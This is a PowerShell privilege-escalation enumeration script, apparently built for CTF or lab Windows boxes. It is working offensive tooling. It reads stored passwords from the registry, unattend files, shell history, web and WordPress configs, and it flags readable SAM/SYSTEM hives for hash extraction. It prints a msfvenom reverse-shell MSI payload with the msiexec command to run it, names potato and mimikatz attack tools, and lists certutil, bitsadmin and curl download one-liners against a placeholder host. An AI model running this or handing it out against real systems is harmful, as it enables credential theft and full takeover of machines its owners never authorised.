<#
.SYNOPSIS
    GojoLocal v2.0 - Six Eyes Standalone Workstation Enumeration.
    Pure local privesc checks targeting critical files, services, binaries, paths, registry keys,
    scheduled tasks, stored credentials, network services, and more.
.PARAMETER ExportPath
    Optional path to export findings to a structured JSON file.
.EXAMPLE
    .\gojo.ps1 -ExportPath .\local_wins.json
#>
param (
    [string]$ExportPath = ""
)

$OutputEncoding = [System.Text.Encoding]::UTF8
$Host.UI.RawUI.WindowTitle = "GojoLocal - Six Eyes Local Active"

# Initialize findings repository for JSON export
$GojoReport = [ordered]@{
    ScanTime           = (Get-Date -Format "yyyy-MM-dd HH:mm:ss")
    LocalPrivs         = @()
    LocalServiceVulns  = @()
    RegistryFlaws      = @()
    WritableRegKeys    = @()
    FilesWithCreds     = @()
    ScheduledTaskVulns = @()
    NetworkFindings    = @()
    QuickWins          = @()
}

function Write-Section ($Title) { Write-Host "`n[=== $Title ===]" -ForegroundColor Cyan -BackgroundColor DarkBlue }
function Write-Win ($Message) { Write-Host "[!] CRITICAL WIN: $Message" -ForegroundColor Red -BackgroundColor Black }
function Write-Info ($Message) { Write-Host "[*] $Message" -ForegroundColor Yellow }
function Write-Good ($Message) { Write-Host "[+] $Message" -ForegroundColor Green }

Clear-Host
Write-Host "====================================================================" -ForegroundColor Magenta
Write-Host "                            GOJOLOCAL v2.0                          " -ForegroundColor Magenta
Write-Host "  [ Services + Registry + Creds + Tasks + Network + Potato + More ] " -ForegroundColor Magenta
Write-Host "====================================================================" -ForegroundColor Magenta

# ====================================================================
# [ VISUAL PRE-FLIGHT CHECKLIST ]
# ====================================================================
Write-Section "PRE-FLIGHT CHECKLISTS SUMMARY"
Write-Good "[X] User & Group Enumeration Engine Loaded"
Write-Good "[X] Token Privilege Audit Engine Loaded"
Write-Good "[X] AlwaysInstallElevated Engine Loaded"
Write-Good "[X] Service Misconfigurations Engine Loaded"
Write-Good "[X] Unquoted Service Paths Engine Loaded"
Write-Good "[X] Modifiable Service Binaries Engine Loaded"
Write-Good "[X] Writable Registry Keys Engine Loaded"
Write-Good "[X] Scheduled Tasks Engine Loaded"
Write-Good "[X] Credential Harvesting Engine Loaded"
Write-Good "[X] Network & Internal Services Engine Loaded"
Write-Good "[X] Installed Software Engine Loaded"
Write-Good "[X] AutoRun & Startup Engine Loaded"
Write-Good "[X] AV / Firewall Detection Engine Loaded"
Write-Good "[X] Potato Attack Assessment Engine Loaded"
Write-Good "[X] Quick Wins Summary Engine Loaded"

# ====================================================================
# [ 1. SYSTEM & USER IDENTITY ]
# ====================================================================
Write-Section "System & User Identity"

Write-Info "Current User:"
whoami
Write-Info "Hostname:"
hostname
Write-Info "OS Version:"
[System.Environment]::OSVersion | Format-List *
Write-Info "System Info:"
systeminfo | Select-String "OS Name|OS Version|System Type|Hotfix" 2>$null

# ====================================================================
# [ 2. USER & GROUP ENUMERATION ]
# ====================================================================
Write-Section "User & Group Enumeration"

Write-Info "Local Users:"
net user 2>$null

Write-Info "Local Administrators Group:"
net localgroup Administrators 2>$null

Write-Info "Current User Groups:"
whoami /groups 2>$null

# Domain check
$Domain = (Get-WmiObject Win32_ComputerSystem -ErrorAction SilentlyContinue).Domain
if ($Domain -and $Domain -notmatch "WORKGROUP") {
    Write-Win "Machine is domain-joined: $Domain"
    Write-Info "Domain Controllers:"
    nltest /dclist:$Domain 2>$null
    Write-Info "Domain Users (first 20):"
    net user /domain 2>$null | Select-Object -First 20
    Write-Info "Domain Admins:"
    net group "Domain Admins" /domain 2>$null
}

# ====================================================================
# [ 3. HIGH-IMPACT USER PRIVILEGES ]
# ====================================================================
Write-Section "Token Privileges Audit"
$Tokens = whoami /priv 2>$null

$PrivMap = @{
    "SeImpersonatePrivilege"  = "Potato attacks (PrintSpoofer, GodPotato, SweetPotato, JuicyPotato)"
    "SeAssignPrimaryTokenPrivilege" = "Potato attacks (JuicyPotato, RoguePotato)"
    "SeDebugPrivilege"        = "Dump LSASS, inject into processes"
    "SeBackupPrivilege"       = "Read any file (SAM/SYSTEM), copy sensitive data"
    "SeRestorePrivilege"      = "Write any file, DLL hijack, service binary replacement"
    "SeTakeOwnershipPrivilege"= "Take ownership of any object, then modify ACLs"
    "SeLoadDriverPrivilege"   = "Load malicious kernel drivers"
    "SeTcbPrivilege"          = "Act as part of the OS - full SYSTEM"
    "SeManageVolumePrivilege" = "Arbitrary file write via volume management"
    "SeCreateTokenPrivilege"  = "Create arbitrary access tokens"
}

foreach ($Priv in $PrivMap.Keys) {
    if ($Tokens -match $Priv) {
        Write-Win "High-Impact Privilege: $Priv"
        Write-Info "  -> Attack: $($PrivMap[$Priv])"
        $GojoReport.LocalPrivs += "$Priv - $($PrivMap[$Priv])"
    }
}

# ====================================================================
# [ 4. POTATO ATTACK ASSESSMENT ]
# ====================================================================
Write-Section "Potato Attack Assessment"

$HasImpersonate = $Tokens -match "SeImpersonatePrivilege"
$HasAssignPrimary = $Tokens -match "SeAssignPrimaryTokenPrivilege"

if ($HasImpersonate -or $HasAssignPrimary) {
    Write-Win "Potato attack viable! SeImpersonate or SeAssignPrimaryToken present."

    # OS version determines which potato works
    $OSVersion = [System.Environment]::OSVersion.Version
    $BuildNumber = $OSVersion.Build

    Write-Info "OS Build: $BuildNumber"
    Write-Info "Recommended tools:"

    if ($BuildNumber -ge 17763) {
        Write-Good "  -> PrintSpoofer.exe -i -c cmd (Windows 10 1809+ / Server 2019+)"
        Write-Good "  -> GodPotato.exe -cmd 'cmd /c whoami' (Works on most modern Windows)"
        Write-Good "  -> SweetPotato.exe (Broad compatibility)"
    }
    if ($BuildNumber -lt 17763) {
        Write-Good "  -> JuicyPotato.exe -l 1337 -t * -p cmd.exe -a '/c whoami' (Pre-2019)"
        Write-Good "  -> RoguePotato.exe (Requires network callback)"
    }
    Write-Good "  -> GodPotato works across most versions - try this first"

    $GojoReport.QuickWins += "Potato attack viable"
} else {
    Write-Info "No impersonation privileges - potato attacks not viable."
}

# ====================================================================
# [ 5. REGISTRY & ALWAYSINSTALLELEVATED AUDITS ]
# ====================================================================
Write-Section "Registry Attack Surface & AlwaysInstallElevated"

# AlwaysInstallElevated Check (Shenzi box technique)
$AIE_HKLM = $null
$AIE_HKCU = $null
try { $AIE_HKLM = (Get-ItemProperty "HKLM:\SOFTWARE\Policies\Microsoft\Windows\Installer" -Name AlwaysInstallElevated -ErrorAction SilentlyContinue).AlwaysInstallElevated } catch {}
try { $AIE_HKCU = (Get-ItemProperty "HKCU:\SOFTWARE\Policies\Microsoft\Windows\Installer" -Name AlwaysInstallElevated -ErrorAction SilentlyContinue).AlwaysInstallElevated } catch {}

Write-Info "HKLM AlwaysInstallElevated: $(if ($AIE_HKLM -eq 1) {'ENABLED'} else {'Disabled/Not Set'})"
Write-Info "HKCU AlwaysInstallElevated: $(if ($AIE_HKCU -eq 1) {'ENABLED'} else {'Disabled/Not Set'})"

if ($AIE_HKLM -eq 1 -and $AIE_HKCU -eq 1) {
    Write-Win "AlwaysInstallElevated is ENABLED in BOTH hives!"
    Write-Win "Attack: msfvenom -p windows/x64/shell_reverse_tcp LHOST=<IP> LPORT=<PORT> -f msi -o shell.msi"
    Write-Win "Execute: msiexec /quiet /qn /i shell.msi"
    $GojoReport.RegistryFlaws += "AlwaysInstallElevated Enabled"
    $GojoReport.QuickWins += "AlwaysInstallElevated -> msi payload -> SYSTEM"
} else {
    Write-Info "AlwaysInstallElevated is secure or unconfigured."
}

# AutoLogon Credentials
Write-Info "Checking AutoLogon credentials..."
$AutoLogon = Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" -ErrorAction SilentlyContinue
if ($AutoLogon.DefaultPassword) {
    Write-Win "AutoLogon Password Found! User: $($AutoLogon.DefaultUserName) Pass: $($AutoLogon.DefaultPassword)"
    $GojoReport.FilesWithCreds += "AutoLogon: $($AutoLogon.DefaultUserName):$($AutoLogon.DefaultPassword)"
} elseif ($AutoLogon.DefaultUserName) {
    Write-Info "AutoLogon user set ($($AutoLogon.DefaultUserName)) but no password stored in registry."
}

# ====================================================================
# [ 6. WRITABLE SERVICE REGISTRY KEYS AUDIT ]
# ====================================================================
Write-Section "Writable Registry Keys Audit"
Write-Info "Scanning HKLM Services registry hive for modifiable service objects..."

$ServicesHive = "HKLM:\SYSTEM\CurrentControlSet\Services"
if (Test-Path $ServicesHive) {
    $SubKeys = Get-ChildItem -Path $ServicesHive -ErrorAction SilentlyContinue
    foreach ($Key in $SubKeys) {
        try {
            $Acl = Get-Acl $Key.PSPath -ErrorAction SilentlyContinue
            if ($Acl) {
                foreach ($Access in $Acl.Access) {
                    if ($Access.IdentityReference -match "Everyone|Users|Authenticated Users" -and $Access.FileSystemRights -match "Write|SetValue|CreateSubKey|FullControl") {
                        Write-Win "Modifiable Service Key: [$($Key.PSChildName)] writable by [$($Access.IdentityReference)]"
                        $GojoReport.WritableRegKeys += "Writable Service Key: $($Key.PSChildName)"
                    }
                }
            }
        } catch { continue }
    }
}

# ====================================================================
# [ 7. SERVICES, BINARIES, AND UNQUOTED PATHS AUDIT ]
# ====================================================================
Write-Section "Service & Binary Configurations"

$Services = Get-WmiObject Win32_Service | Select-Object Name, PathName, StartMode, StartName, State
foreach ($Service in $Services) {
    # Unquoted Service Paths Check
    if ($Service.PathName -and $Service.PathName.Trim().StartsWith('"') -eq $false -and $Service.PathName -like "* *" -and $Service.PathName -notlike "*C:\Windows\*") {
        Write-Win "Unquoted Service Path: Name [$($Service.Name)] -> Path [$($Service.PathName)] (StartMode: $($Service.StartMode))"
        $GojoReport.LocalServiceVulns += "Unquoted Service Path: $($Service.Name)"
    }

    # Modifiable Service Binaries Check
    if ($Service.PathName -match '^"([^"]+)"' -or $Service.PathName -match '^([^\s]+)') {
        $BinaryPath = $Matches[1]
        if ($BinaryPath -and (Test-Path $BinaryPath -ErrorAction SilentlyContinue)) {
            $Acl = Get-Acl $BinaryPath -ErrorAction SilentlyContinue
            if ($Acl) {
                foreach ($Access in $Acl.Access) {
                    if ($Access.IdentityReference -match "Everyone|Users|Authenticated Users" -and $Access.FileSystemRights -match "Write|Modify|FullControl") {
                        Write-Win "Modifiable Service Binary: Service [$($Service.Name)] -> File [$BinaryPath] modifiable by [$($Access.IdentityReference)]"
                        $GojoReport.LocalServiceVulns += "Modifiable Service Binary: $($Service.Name) ($BinaryPath)"
                    }
                }
            }
        }
    }
}

# Modifiable Service Configurations (sc.exe permissions)
Write-Info "Checking for services with modifiable configurations..."
$AllServices = Get-WmiObject Win32_Service | Where-Object { $_.PathName -notlike "*C:\Windows\System32\svchost*" }
foreach ($Svc in $AllServices) {
    try {
        $SdOutput = sc.exe sdshow $Svc.Name 2>$null
        if ($SdOutput -match "A;;.*RP.*WP.*DT.*;;;(BU|WD|AU)") {
            Write-Win "Service [$($Svc.Name)] has weak DACL - modifiable by low-priv users!"
            $GojoReport.LocalServiceVulns += "Weak DACL: $($Svc.Name)"
        }
    } catch { continue }
}

# ====================================================================
# [ 8. SCHEDULED TASKS ]
# ====================================================================
Write-Section "Scheduled Tasks Audit"

Write-Info "Enumerating non-Microsoft scheduled tasks..."
$Tasks = schtasks /query /fo CSV /v 2>$null | ConvertFrom-Csv -ErrorAction SilentlyContinue
if ($Tasks) {
    $CustomTasks = $Tasks | Where-Object {
        $_."Task To Run" -ne "N/A" -and
        $_."TaskName" -notmatch "\\Microsoft\\" -and
        $_."Task To Run" -notmatch "C:\\Windows\\system32" -and
        $_."Author" -notmatch "Microsoft"
    }

    foreach ($Task in $CustomTasks) {
        $TaskName = $_.TaskName
        $TaskRun = $_."Task To Run"
        $RunAs = $_."Run As User"

        Write-Info "Task: $($Task.TaskName)"
        Write-Info "  Command: $($Task.'Task To Run')"
        Write-Info "  Run As: $($Task.'Run As User')"
        Write-Info "  Schedule: $($Task.'Scheduled Type') $($Task.'Start Time')"

        # Check if the binary/script is writable
        $TaskBinary = ($Task."Task To Run" -split ' ')[0].Trim('"')
        if ($TaskBinary -and (Test-Path $TaskBinary -ErrorAction SilentlyContinue)) {
            $Acl = Get-Acl $TaskBinary -ErrorAction SilentlyContinue
            if ($Acl) {
                foreach ($Access in $Acl.Access) {
                    if ($Access.IdentityReference -match "Everyone|Users|Authenticated Users|$env:USERNAME" -and $Access.FileSystemRights -match "Write|Modify|FullControl") {
                        Write-Win "WRITABLE Scheduled Task Binary: $TaskBinary (Runs as: $($Task.'Run As User'))"
                        $GojoReport.ScheduledTaskVulns += "Writable Task Binary: $TaskBinary (runs as $($Task.'Run As User'))"
                    }
                }
            }
        }
        Write-Host ""
    }
} else {
    Write-Info "Could not enumerate scheduled tasks."
}

# ====================================================================
# [ 9. CLEARTEXT CREDENTIAL FILES ]
# ====================================================================
Write-Section "Cleartext Credential Harvesting"

# Unattended Install Files
Write-Info "Checking unattended install files..."
$CredFiles = @(
    "C:\Windows\Panther\Unattend.xml",
    "C:\Windows\Panther\Unattended.xml",
    "C:\Windows\Panther\Sysprep\unattend.xml",
    "C:\Windows\System32\Sysprep\unattend.xml",
    "C:\Windows\Panther\Unattend\Unattend.xml",
    "C:\Unattend.xml",
    "C:\Windows\system32\sysprep.inf",
    "C:\Windows\system32\sysprep\sysprep.xml"
)
foreach ($File in $CredFiles) {
    if (Test-Path $File -ErrorAction SilentlyContinue) {
        Write-Win "Unattended Setup File: $File"
        Write-Info "  Check for <Password> and <AutoLogon> elements with Base64 or plaintext creds"
        $GojoReport.FilesWithCreds += "Unattend File: $File"
        # Try to extract passwords
        $Content = Get-Content $File -Raw -ErrorAction SilentlyContinue
        if ($Content -match "(?i)<Password>.*?<Value>(.*?)</Value>") {
            Write-Win "  Password value found in file!"
        }
    }
}

# PowerShell History
Write-Info "Checking PowerShell history files..."
$HistPaths = @(
    "$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt"
)
# Check all users' history if accessible
Get-ChildItem "C:\Users\*\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt" -ErrorAction SilentlyContinue | ForEach-Object {
    $HistPaths += $_.FullName
}
$HistPaths = $HistPaths | Select-Object -Unique

foreach ($HistPath in $HistPaths) {
    if (Test-Path $HistPath -ErrorAction SilentlyContinue) {
        if ((Get-Item $HistPath).Length -gt 0) {
            Write-Win "PowerShell History: $HistPath"
            $GojoReport.FilesWithCreds += "PS History: $HistPath"
            # Search for credential-related commands
            $HistContent = Get-Content $HistPath -ErrorAction SilentlyContinue
            $CredLines = $HistContent | Select-String -Pattern "password|credential|secret|key|token|ConvertTo-SecureString|net use|runas|PSCredential" -ErrorAction SilentlyContinue
            if ($CredLines) {
                Write-Win "  Credential-related commands found in history!"
                $CredLines | Select-Object -First 5 | ForEach-Object { Write-Info "    -> $_" }
            }
            Write-Info "  Last 5 commands:"
            $HistContent | Select-Object -Last 5 | ForEach-Object { Write-Info "    -> $_" }
        }
    }
}

# Stored Credentials (cmdkey)
Write-Info "Checking stored credentials (cmdkey)..."
$CmdkeyOutput = cmdkey /list 2>$null
if ($CmdkeyOutput -match "Target:") {
    Write-Win "Stored credentials found!"
    Write-Info "  Use: runas /savecred /user:<username> cmd.exe"
    $CmdkeyOutput | ForEach-Object { Write-Info "  $_" }
    $GojoReport.FilesWithCreds += "Stored Credentials (cmdkey)"
} else {
    Write-Info "No stored credentials found."
}

# Windows Credential Manager (Vault)
Write-Info "Checking Windows Vault..."
$VaultOutput = & vaultcmd /list 2>$null
if ($VaultOutput) {
    $VaultOutput | ForEach-Object { Write-Info "  $_" }
}

# SAM & SYSTEM Backup Files
Write-Info "Checking for SAM/SYSTEM backup files..."
$SamPaths = @(
    "C:\Windows\Repair\SAM",
    "C:\Windows\Repair\SYSTEM",
    "C:\Windows\System32\config\RegBack\SAM",
    "C:\Windows\System32\config\RegBack\SYSTEM",
    "C:\Windows\System32\config\SAM",
    "C:\Windows\System32\config\SYSTEM"
)
foreach ($SamFile in $SamPaths) {
    if (Test-Path $SamFile -ErrorAction SilentlyContinue) {
        try {
            $null = Get-Content $SamFile -TotalCount 1 -ErrorAction Stop
            Write-Win "READABLE SAM/SYSTEM file: $SamFile -> Extract hashes with secretsdump.py!"
            $GojoReport.FilesWithCreds += "Readable SAM/SYSTEM: $SamFile"
        } catch {
            Write-Info "Exists but locked: $SamFile"
        }
    }
}

# DPAPI Master Keys
Write-Info "Checking for DPAPI credential files..."
$DPAPIPath = "$env:APPDATA\Microsoft\Credentials"
if (Test-Path $DPAPIPath -ErrorAction SilentlyContinue) {
    $DPAPIFiles = Get-ChildItem $DPAPIPath -ErrorAction SilentlyContinue
    if ($DPAPIFiles) {
        Write-Info "DPAPI credential files found: $($DPAPIFiles.Count) files"
        Write-Info "  Decrypt with: mimikatz dpapi::cred /in:<file>"
    }
}

# IIS Web.config files
Write-Info "Checking for web.config files with connection strings..."
$WebConfigs = @(
    "C:\inetpub\wwwroot\web.config",
    "C:\inetpub\wwwroot\web.config.bak"
)
Get-ChildItem "C:\inetpub" -Recurse -Filter "web.config" -ErrorAction SilentlyContinue | ForEach-Object {
    $WebConfigs += $_.FullName
}
$WebConfigs = $WebConfigs | Select-Object -Unique
foreach ($WC in $WebConfigs) {
    if (Test-Path $WC -ErrorAction SilentlyContinue) {
        Write-Win "web.config found: $WC"
        $WCContent = Get-Content $WC -Raw -ErrorAction SilentlyContinue
        if ($WCContent -match "(?i)(connectionString|password|pwd|user id|uid)") {
            Write-Win "  Connection string or credentials detected!"
        }
        $GojoReport.FilesWithCreds += "web.config: $WC"
    }
}

# XAMPP / Apache configs (Shenzi-style)
Write-Info "Checking for XAMPP/Apache/PHP configs..."
$XamppPaths = @(
    "C:\xampp\passwords.txt",
    "C:\xampp\htdocs\wp-config.php",
    "C:\xampp\apache\conf\httpd.conf",
    "C:\xampp\mysql\bin\my.ini",
    "C:\xampp\phpMyAdmin\config.inc.php"
)
foreach ($XP in $XamppPaths) {
    if (Test-Path $XP -ErrorAction SilentlyContinue) {
        Write-Win "XAMPP config: $XP"
        if ($XP -match "password|config") {
            $XContent = Get-Content $XP -ErrorAction SilentlyContinue | Select-String -Pattern "password|passwd|pass|secret|key" -ErrorAction SilentlyContinue
            $XContent | Select-Object -First 3 | ForEach-Object { Write-Info "  -> $_" }
        }
        $GojoReport.FilesWithCreds += "XAMPP: $XP"
    }
}

# WordPress config files
Write-Info "Checking for WordPress config files..."
Get-ChildItem "C:\inetpub","C:\xampp\htdocs","C:\wamp\www","C:\nginx\html" -Recurse -Filter "wp-config.php" -ErrorAction SilentlyContinue -Depth 3 | ForEach-Object {
    Write-Win "wp-config.php: $($_.FullName)"
    Get-Content $_.FullName -ErrorAction SilentlyContinue | Select-String "DB_PASSWORD|DB_USER|AUTH_KEY|SECURE_AUTH" | Select-Object -First 5 | ForEach-Object { Write-Info "  -> $_" }
    $GojoReport.FilesWithCreds += "wp-config: $($_.FullName)"
}

# ====================================================================
# [ 10. NETWORK & INTERNAL SERVICES ]
# ====================================================================
Write-Section "Network & Internal Services"

Write-Info "Listening ports:"
netstat -ano | Select-String "LISTENING" 2>$null

Write-Info ""
Write-Info "Localhost-only services (port forward targets):"
netstat -ano | Select-String "LISTENING" | Select-String "127.0.0.1:|0.0.0.0:" 2>$null

# Identify common internal services
Write-Info ""
Write-Info "Common internal service port check:"
$InternalPorts = @{
    "3306" = "MySQL/MariaDB"
    "5432" = "PostgreSQL"
    "1433" = "MSSQL"
    "6379" = "Redis"
    "8080" = "HTTP Alt / Jenkins / Tomcat"
    "8443" = "HTTPS Alt"
    "9090" = "Management Console"
    "27017"= "MongoDB"
    "5985" = "WinRM HTTP"
    "5986" = "WinRM HTTPS"
    "8888" = "Jupyter / Dev Server"
}
$NetstatOutput = netstat -ano 2>$null
foreach ($Port in $InternalPorts.Keys) {
    if ($NetstatOutput -match ":${Port}\s") {
        Write-Win "Port $Port ($($InternalPorts[$Port])) is listening!"
        $GojoReport.NetworkFindings += "Listening: $Port ($($InternalPorts[$Port]))"
    }
}

# Network interfaces & routing
Write-Info ""
Write-Info "Network Interfaces:"
ipconfig /all 2>$null | Select-String "IPv4|Subnet|Gateway|DNS|Description"

Write-Info ""
Write-Info "ARP Table:"
arp -a 2>$null

Write-Info ""
Write-Info "Routing Table:"
route print 2>$null | Select-String "0.0.0.0|Network"

# SMB Shares
Write-Info ""
Write-Info "Local SMB Shares:"
net share 2>$null

# ====================================================================
# [ 11. INSTALLED SOFTWARE ]
# ====================================================================
Write-Section "Installed Software Audit"

Write-Info "Installed Programs (x64):"
Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\*" -ErrorAction SilentlyContinue |
    Where-Object { $_.DisplayName } |
    Select-Object DisplayName, DisplayVersion, Publisher |
    Sort-Object DisplayName |
    Format-Table -AutoSize

Write-Info "Installed Programs (x86):"
Get-ItemProperty "HKLM:\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*" -ErrorAction SilentlyContinue |
    Where-Object { $_.DisplayName } |
    Select-Object DisplayName, DisplayVersion, Publisher |
    Sort-Object DisplayName |
    Format-Table -AutoSize

# Check Program Files for non-standard software
Write-Info "Non-standard Program Files directories:"
Get-ChildItem "C:\Program Files","C:\Program Files (x86)" -ErrorAction SilentlyContinue |
    Where-Object { $_.Name -notmatch "Common Files|Internet Explorer|Windows|Microsoft|Reference|dotnet|PackageManagement" } |
    ForEach-Object { Write-Info "  $($_.FullName)" }

# ====================================================================
# [ 12. AUTORUN & STARTUP ]
# ====================================================================
Write-Section "AutoRun & Startup Programs"

Write-Info "Startup folder contents:"
$StartupPaths = @(
    "$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Startup",
    "C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup"
)
foreach ($SP in $StartupPaths) {
    if (Test-Path $SP -ErrorAction SilentlyContinue) {
        Write-Info "  $SP :"
        Get-ChildItem $SP -ErrorAction SilentlyContinue | ForEach-Object {
            Write-Info "    $($_.Name)"
            if ((Get-Acl $_.FullName -ErrorAction SilentlyContinue).Access | Where-Object { $_.IdentityReference -match "Everyone|Users|Authenticated Users" -and $_.FileSystemRights -match "Write|Modify|FullControl" }) {
                Write-Win "    ^^ WRITABLE startup item!"
            }
        }
    }
}

Write-Info "Registry AutoRun keys:"
$AutoRunKeys = @(
    "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run",
    "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce",
    "HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run",
    "HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce"
)
foreach ($ARKey in $AutoRunKeys) {
    if (Test-Path $ARKey -ErrorAction SilentlyContinue) {
        $Props = Get-ItemProperty $ARKey -ErrorAction SilentlyContinue
        $Props.PSObject.Properties | Where-Object { $_.Name -notmatch "^PS" } | ForEach-Object {
            Write-Info "  [$ARKey] $($_.Name) = $($_.Value)"
            # Check if the autorun binary path is writable
            $ARBinary = ($_.Value -split ' ')[0].Trim('"')
            if ($ARBinary -and (Test-Path $ARBinary -ErrorAction SilentlyContinue)) {
                $ARBAcl = Get-Acl $ARBinary -ErrorAction SilentlyContinue
                if ($ARBAcl.Access | Where-Object { $_.IdentityReference -match "Everyone|Users|Authenticated Users" -and $_.FileSystemRights -match "Write|Modify|FullControl" }) {
                    Write-Win "  WRITABLE AutoRun binary: $ARBinary"
                    $GojoReport.QuickWins += "Writable AutoRun: $ARBinary"
                }
            }
        }
    }
}

# ====================================================================
# [ 13. DLL HIJACKING OPPORTUNITIES ]
# ====================================================================
Write-Section "DLL Hijacking Opportunities"

Write-Info "Checking for writable Program Files directories..."
Get-ChildItem "C:\Program Files","C:\Program Files (x86)" -Directory -ErrorAction SilentlyContinue | ForEach-Object {
    $DirAcl = Get-Acl $_.FullName -ErrorAction SilentlyContinue
    if ($DirAcl.Access | Where-Object { $_.IdentityReference -match "Everyone|Users|Authenticated Users" -and $_.FileSystemRights -match "Write|Modify|FullControl" }) {
        Write-Win "Writable Program Directory: $($_.FullName) -> DLL hijack potential!"
        $GojoReport.QuickWins += "Writable ProgramFiles dir: $($_.FullName)"
    }
}

# Check PATH directories for writability
Write-Info "Checking writable directories in system PATH..."
$SysPath = [System.Environment]::GetEnvironmentVariable("PATH", "Machine") -split ";"
foreach ($PathDir in $SysPath) {
    if ($PathDir -and (Test-Path $PathDir -ErrorAction SilentlyContinue)) {
        $PathAcl = Get-Acl $PathDir -ErrorAction SilentlyContinue
        if ($PathAcl.Access | Where-Object { $_.IdentityReference -match "Everyone|Users|Authenticated Users" -and $_.FileSystemRights -match "Write|Modify|FullControl" }) {
            Write-Win "Writable system PATH directory: $PathDir -> DLL/binary hijack!"
            $GojoReport.QuickWins += "Writable PATH dir: $PathDir"
        }
    }
}

# ====================================================================
# [ 14. ANTIVIRUS & FIREWALL ]
# ====================================================================
Write-Section "Antivirus & Firewall Status"

# Windows Defender
Write-Info "Windows Defender Status:"
$DefenderStatus = Get-MpComputerStatus -ErrorAction SilentlyContinue
if ($DefenderStatus) {
    Write-Info "  Real-time Protection: $($DefenderStatus.RealTimeProtectionEnabled)"
    Write-Info "  AV Signature Version: $($DefenderStatus.AntivirusSignatureVersion)"
    if (-not $DefenderStatus.RealTimeProtectionEnabled) {
        Write-Win "Windows Defender Real-time Protection is DISABLED!"
    }
} else {
    Write-Info "  Could not query Defender status."
}

# AppLocker
Write-Info "AppLocker Policy:"
Get-AppLockerPolicy -Effective -ErrorAction SilentlyContinue | Select-Object -ExpandProperty RuleCollections -ErrorAction SilentlyContinue | ForEach-Object {
    Write-Info "  AppLocker rules found - check for bypass opportunities"
}

# Firewall profiles
Write-Info "Firewall Profiles:"
netsh advfirewall show allprofiles state 2>$null

Write-Info "Firewall Rules (Inbound Allow):"
netsh advfirewall firewall show rule name=all dir=in 2>$null | Select-String "Rule Name|Enabled|Action|LocalPort" | Select-Object -First 40

# ====================================================================
# [ 15. FILE TRANSFER TOOLS AVAILABILITY ]
# ====================================================================
Write-Section "File Transfer Tools Check"

$TransferTools = @{
    "certutil.exe"  = "certutil -urlcache -split -f http://<IP>/file.exe file.exe"
    "powershell.exe"= "iwr -uri http://<IP>/file.exe -outfile file.exe"
    "bitsadmin.exe" = "bitsadmin /transfer job http://<IP>/file.exe C:\temp\file.exe"
    "curl.exe"      = "curl http://<IP>/file.exe -o file.exe"
    "wget.exe"      = "wget http://<IP>/file.exe -O file.exe"
}

foreach ($Tool in $TransferTools.Keys) {
    $ToolPath = Get-Command $Tool -ErrorAction SilentlyContinue
    if ($ToolPath) {
        Write-Good "$Tool available at: $($ToolPath.Source)"
        Write-Info "  Usage: $($TransferTools[$Tool])"
    } else {
        Write-Info "$Tool not found."
    }
}

# ====================================================================
# [ 16. QUICK WINS SUMMARY ]
# ====================================================================
Write-Section "QUICK WINS SUMMARY"
Write-Host "====================================================================" -ForegroundColor Red
Write-Host "                     ACTIONABLE FINDINGS                            " -ForegroundColor Red
Write-Host "====================================================================" -ForegroundColor Red

# Potato check
if ($HasImpersonate -or $HasAssignPrimary) {
    Write-Win "POTATO ATTACK: SeImpersonate/SeAssignPrimaryToken present -> PrintSpoofer / GodPotato / SweetPotato"
}

# AlwaysInstallElevated
if ($AIE_HKLM -eq 1 -and $AIE_HKCU -eq 1) {
    Write-Win "ALWAYSINSTALLELEVATED: Both hives enabled -> msfvenom msi payload -> SYSTEM"
}

# Stored creds
if ($CmdkeyOutput -match "Target:") {
    Write-Win "STORED CREDENTIALS: runas /savecred /user:<user> cmd.exe"
}

# AutoLogon
if ($AutoLogon.DefaultPassword) {
    Write-Win "AUTOLOGON PASSWORD: $($AutoLogon.DefaultUserName):$($AutoLogon.DefaultPassword)"
}

# Writable services, tasks, autoruns from report
foreach ($QW in $GojoReport.QuickWins) {
    Write-Win $QW
}

foreach ($SV in $GojoReport.LocalServiceVulns) {
    Write-Win "SERVICE: $SV"
}

foreach ($TV in $GojoReport.ScheduledTaskVulns) {
    Write-Win "SCHEDULED TASK: $TV"
}

foreach ($CF in $GojoReport.FilesWithCreds) {
    Write-Win "CREDENTIALS: $CF"
}

if ($GojoReport.QuickWins.Count -eq 0 -and $GojoReport.LocalServiceVulns.Count -eq 0 -and
    $GojoReport.ScheduledTaskVulns.Count -eq 0 -and $GojoReport.FilesWithCreds.Count -eq 0 -and
    -not $HasImpersonate -and -not ($AIE_HKLM -eq 1 -and $AIE_HKCU -eq 1)) {
    Write-Info "No quick wins found. Consider: kernel exploits, manual service inspection, or running WinPEAS."
    Write-Info "  -> searchsploit windows $(([System.Environment]::OSVersion.Version.Build))"
}

Write-Host "====================================================================" -ForegroundColor Red

# ====================================================================
# [ DATA EXPORT ]
# ====================================================================
if ($ExportPath) {
    Write-Section "Exporting Results"
    try {
        $GojoReport | ConvertTo-Json -Depth 4 | Out-File -FilePath $ExportPath -Encoding utf8 -Force
        Write-Good "Findings saved to JSON target: $ExportPath"
    } catch {
        Write-Host "[-] Export failed: $_" -ForegroundColor Red
    }
}

Write-Section "GojoLocal Scan Complete. Nah I win."
